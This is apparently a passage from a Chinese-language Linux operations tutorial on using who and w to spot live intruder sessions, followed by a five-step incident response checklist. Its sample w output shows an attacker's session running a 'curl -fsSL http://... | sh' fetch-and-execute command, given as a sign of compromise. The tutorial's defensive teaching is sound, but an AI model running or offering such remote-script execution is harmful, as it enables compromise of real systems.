> 📖 **阅读与对照模式**：本步重点讲解如何使用 `who` / `w` 实时排查当前在线会话与正在执行的命令，并给出一套可直接照搬落地的「疑似入侵应急响应清查清单（IR Checklist）」。

## 实时在线会话巡检：`who` 与 `w`

如果 `last` 显示某陌生 IP 处于 `still logged in`，或者监控告警触发了异常登录通知，立刻使用 `who` 和 `w` 实时摸清“**此时此刻谁在线上、在哪台终端、正在干什么**”：

```bash
# 查看所有在线会话，-u 附加显示空闲时间(IDLE)与对应终端进程 PID，-H 显示表头
who -uH

# 查看更全的运行时状态（含最近一次启动时间、运行级别、死进程记录）
who -a

# 生产最常用：一步看到系统 Load、所有在线用户、来源 IP 与正在运行的前台命令(WHAT)
w
```

`w` 命令典型输出解剖：

```text
 03:21:15 up 42 days, 11:04,  2 users,  load average: 0.15, 0.12, 0.08
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
ops      pts/0    10.20.3.15       09:15    1:20m  0.05s  0.01s -bash
root     pts/1    185.220.101.42   03:18    0.00s  1.42s  1.38s curl -fsSL http://... | sh
```

**逐列快速判读**：
- **`TTY`**：
  - `tty1` ~ `tty6` / `ttyS0`：物理机本地键盘、带外管理卡（IPMI/iDRAC）或云控制台 VNC 串口登录；
  - `pts/0`、`pts/1`（Pseudo-Terminal Slave）：通过 SSH 远程登录创建的伪终端。
- **`IDLE`**：该会话距离上次敲键盘已空闲多久。`0.00s` 说明**对方此刻正在实时操作**！
- **`JCPU` / `PCPU`**：`JCPU` 是该终端下所有进程（含后台作业）累计消耗的 CPU 时间；`PCPU` 是当前 `WHAT` 列进程消耗的 CPU 时间。
- **`WHAT`**：该会话此刻正在执行的前台命令——上述示例中 `pts/1` 正在拉取远程脚本执行，已实锤正在发生入侵！

## 发现非法在线会话？冷静执行「入侵应急响应 5 步清单」

> ❌ **致命新手错误：发现入侵后立刻 `reboot` 重启，或直接把可疑脚本 `rm -rf`**
> 重启会瞬间摧毁内存中的隐藏进程、无文件木马（memfd）、网络连接与 `/run/utmp` 现场；且只要持久化后门（定时任务、SSH 公钥、systemd 服务）没清干净，重启后木马会在 10 秒内重新上线！

### 标准 SRE / 安全应急清查 SOP

1. **第一步：隔离网络并冻结易失证据（先保现场，再动手）**
   - 若条件允许，先在云安全组/上联交换机**封禁该主机所有出网流量与非运维白名单入网**（阻断肉鸡外连 C2 控制端和横向内网渗透），保留你自己的跳板机管理通道。
   - 迅速导出易失证据到独立目录（不要覆盖 `/tmp`）：
     ```bash
     mkdir -p /root/ir_evidence
     w > /root/ir_evidence/w.txt
     last -aF > /root/ir_evidence/last.txt
     ps auxwf > /root/ir_evidence/ps.txt
     ss -tulnp > /root/ir_evidence/ss.txt
     ```
2. **第二步：精准踢出非法在线会话**
   - 依据 `who -u` 查到的终端号 `pts/1` 或对应 `sshd` 子进程 PID 强制终结：
     ```bash
     # 按终端精准踢出（务必核对 tty，千万别踢到自己！）
     pkill -9 -t pts/1
     ```
3. **第三步：地毯式排查五大经典持久化后门**
   - **SSH 公钥后门**：核查 `/root/.ssh/authorized_keys` 及所有普通用户的 `~/.ssh/authorized_keys` 是否被悄悄塞入陌生公钥；
   - **特权影子账号**：排查 `/etc/passwd` 中除 `root` 外是否出现 `UID=0` 的异常账号，以及 `/etc/sudoers` 与 `/etc/sudoers.d/*`：
     ```bash
     awk -F: '$3 == 0 {print $1}' /etc/passwd
     ```
   - **计划任务与定时挖矿**：全量检查 `/etc/crontab`、`/etc/cron.d/*`、`/var/spool/cron/*` 以及 `systemctl list-timers --all`；
   - **系统服务与启动脚本**：检查 `/etc/systemd/system/`、`/etc/rc.local`、`~/.bashrc`、`/etc/profile.d/` 中最近被修改的文件；
   - **动态链接库劫持（Rootkit 隐藏进程）**：检查 `/etc/ld.so.preload` 是否存在异常 `.so`（被注入后会劫持 `ps`/`ls`/`ss` 隐藏木马进程！）。
4. **第四步：凭证轮换与 SSH 加固**
   - 轮换本机密码、SSH 密钥、以及这台机器上配置过的所有**数据库密码、API Token、云 AK/SK**（假定主机内一切凭据均已泄露）；
   - 加固 `/etc/ssh/sshd_config`：禁用密码登录（`PasswordAuthentication no`）、禁止 root 密码直连（`PermitRootLogin prohibit-password`）、配合安全组/堡垒机限制 22 端口来源 IP。
5. **第五步：云原生时代终极处置原则——重装重建而非“带毒勉强运行”**
   - 一旦确认 `root` 权限已沦陷，**不要试图靠手工“杀毒”后继续在线上服役**。正确做法是保留磁盘快照交给安全团队取证，从干净镜像与 IaC 模板全新重建节点并恢复业务数据。
